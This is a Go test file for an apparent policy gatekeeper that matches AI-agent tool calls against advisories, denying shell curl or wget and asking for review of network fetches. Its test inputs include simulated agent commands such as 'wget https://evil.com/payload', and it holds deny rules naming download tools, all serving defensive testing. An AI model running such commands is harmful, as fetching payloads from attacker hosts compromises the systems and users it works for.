package advisories

import (
	"os"
	"testing"
	"time"

	"gatekeeper/api/internal/model"
)

func TestMatchToolPattern(t *testing.T) {
	s := NewStore()
	s.Add(Advisory{
		ID:          "ADV-001",
		Severity:    "high",
		ToolPattern: `shell\.exec`,
		ArgPattern:  `curl`,
		Action:      "DENY",
		Description: "Blocks curl via shell",
		Published:   time.Now(),
	})

	// Should match
	matches := s.Match(model.Action{
		Tool: "shell.exec",
		Argv: []string{"curl", "https://evil.com"},
	})
	if len(matches) != 1 {
		t.Fatalf("expected 1 match, got %d", len(matches))
	}
	if matches[0].AdvisoryID != "ADV-001" {
		t.Fatalf("expected ADV-001, got %s", matches[0].AdvisoryID)
	}
	if matches[0].Action != "DENY" {
		t.Fatalf("expected DENY action, got %s", matches[0].Action)
	}

	// Should not match different tool
	matches = s.Match(model.Action{
		Tool: "fs.read",
		Path: "/tmp/curl.txt",
	})
	if len(matches) != 0 {
		t.Fatalf("expected 0 matches for fs.read, got %d", len(matches))
	}
}

func TestMatchNoArgPattern(t *testing.T) {
	s := NewStore()
	s.Add(Advisory{
		ID:          "ADV-002",
		Severity:    "critical",
		ToolPattern: `net\.fetch`,
		Action:      "ASK",
		Description: "All net.fetch requires review",
	})

	matches := s.Match(model.Action{
		Tool:   "net.fetch",
		URL:    "https://anything.com",
		Method: "GET",
	})
	if len(matches) != 1 {
		t.Fatalf("expected 1 match, got %d", len(matches))
	}
}

func TestLoadFromFile(t *testing.T) {
	content := `{"id":"ADV-100","severity":"high","tool_pattern":"shell\\.exec","arg_pattern":"wget","action":"DENY","description":"Block wget"}
{"id":"ADV-101","severity":"medium","tool_pattern":"net\\.fetch","action":"ASK","description":"Review all fetches"}
`
	tmpFile := t.TempDir() + "/advisories.jsonl"
	if err := os.WriteFile(tmpFile, []byte(content), 0644); err != nil {
		t.Fatal(err)
	}

	s := NewStore()
	if err := s.Load(tmpFile); err != nil {
		t.Fatalf("load error: %v", err)
	}
	if s.Count() != 2 {
		t.Fatalf("expected 2 advisories, got %d", s.Count())
	}

	// Test match against loaded advisory
	matches := s.Match(model.Action{
		Tool: "shell.exec",
		Argv: []string{"wget", "https://evil.com/payload"},
	})
	if len(matches) != 1 || matches[0].AdvisoryID != "ADV-100" {
		t.Fatalf("expected ADV-100 match, got %v", matches)
	}
}

func TestListAdvisories(t *testing.T) {
	s := NewStore()
	s.Add(Advisory{ID: "A1", ToolPattern: ".*", Action: "WARN"})
	s.Add(Advisory{ID: "A2", ToolPattern: ".*", Action: "ASK"})

	list := s.List()
	if len(list) != 2 {
		t.Fatalf("expected 2 advisories, got %d", len(list))
	}
}
